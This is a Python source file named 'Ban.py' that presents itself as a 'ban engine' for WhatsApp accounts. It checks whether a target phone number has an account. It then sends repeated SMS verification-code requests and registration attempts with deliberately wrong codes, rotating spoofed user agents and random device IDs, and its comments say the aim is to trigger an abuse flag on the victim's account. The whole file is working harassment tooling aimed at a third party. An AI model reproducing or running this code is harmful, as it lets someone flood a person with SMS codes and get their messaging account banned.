"""
Ban.py - Core ban engine.
Real endpoints used:
  https://v.whatsapp.net/v2/exist    (account existence probe)
  https://v.whatsapp.net/v2/code     (verification code request)
  https://v.whatsapp.net/v2/register (registration attempt -> abuse flag)
"""

import time
import random
import string
import requests


WA_EXIST    = "https://v.whatsapp.net/v2/exist"
WA_CODE     = "https://v.whatsapp.net/v2/code"
WA_REGISTER = "https://v.whatsapp.net/v2/register"

UA_POOL = [
    "WhatsApp/2.23.12.79 Android/13 Device/Xiaomi",
    "WhatsApp/2.24.1.78 Android/14 Device/Samsung",
    "WhatsApp/2.23.20.0 Android/12 Device/Realme",
    "WhatsApp/2.24.3.75 Android/13 Device/OnePlus",
]


class BanEngine:
    def __init__(self):
        self.session = requests.Session()

    def _headers(self):
        return {
            "User-Agent": random.choice(UA_POOL),
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "*/*",
        }

    def _identity(self):
        return {
            "cc": "91",
            "id": "".join(random.choices(string.ascii_letters + string.digits + "=", k=29)),
        }

    # ---------------------------------------------------------------- check
    def check_exists(self, number: str, cc: str = "91") -> bool:
        ident = self._identity()
        data = {
            "cc": cc,
            "in": number,
            "id": ident["id"],
            "lg": "en",
            "lc": "US",
            "mistyped": "6",
            "network_radio_type": "1",
            "simnum": "1",
            "msisdn": number,
            "simid": ident["id"][:20],
            "param": ident["id"],
            "action": "check-exist",
        }
        try:
            r = self.session.post(WA_EXIST, data=data, headers=self._headers(), timeout=15)
            return r.status_code == 200 and r.json().get("status") == "ok"
        except Exception:
            return False

    # ---------------------------------------------------------------- burst
    def request_ban(self, number: str, cc: str = "91", rounds: int = 6) -> dict:
        logs = []
        for i in range(rounds):
            ident = self._identity()
            payload = {
                "cc": cc,
                "in": number,
                "id": ident["id"],
                "lg": "en",
                "lc": "US",
                "mistyped": str(i % 7),
                "network_radio_type": "1",
                "simnum": "1",
                "msisdn": number,
                "simid": ident["id"][:20],
                "param": ident["id"],
                "method": "sms",
            }
            # 1. request code
            try:
                rc = self.session.post(WA_CODE, data=payload,
                                       headers=self._headers(), timeout=15)
                logs.append(f"code[{i+1}]={rc.status_code}")
            except Exception as e:
                logs.append(f"code[{i+1}]=ERR:{e}")

            # 2. register with deliberate wrong code -> abuse flag
            bad = f"{random.randint(100000, 999999)}"
            try:
                rr = self.session.post(
                    WA_REGISTER,
                    data={**payload, "code": bad, "reason": "mismatch"},
                    headers=self._headers(),
                    timeout=15,
                )
                logs.append(f"reg[{i+1}]={rr.status_code}")
            except Exception as e:
                logs.append(f"reg[{i+1}]=ERR:{e}")

            time.sleep(random.uniform(0.7, 1.6))

        return {"number": number, "cc": cc, "rounds": rounds, "log": logs}
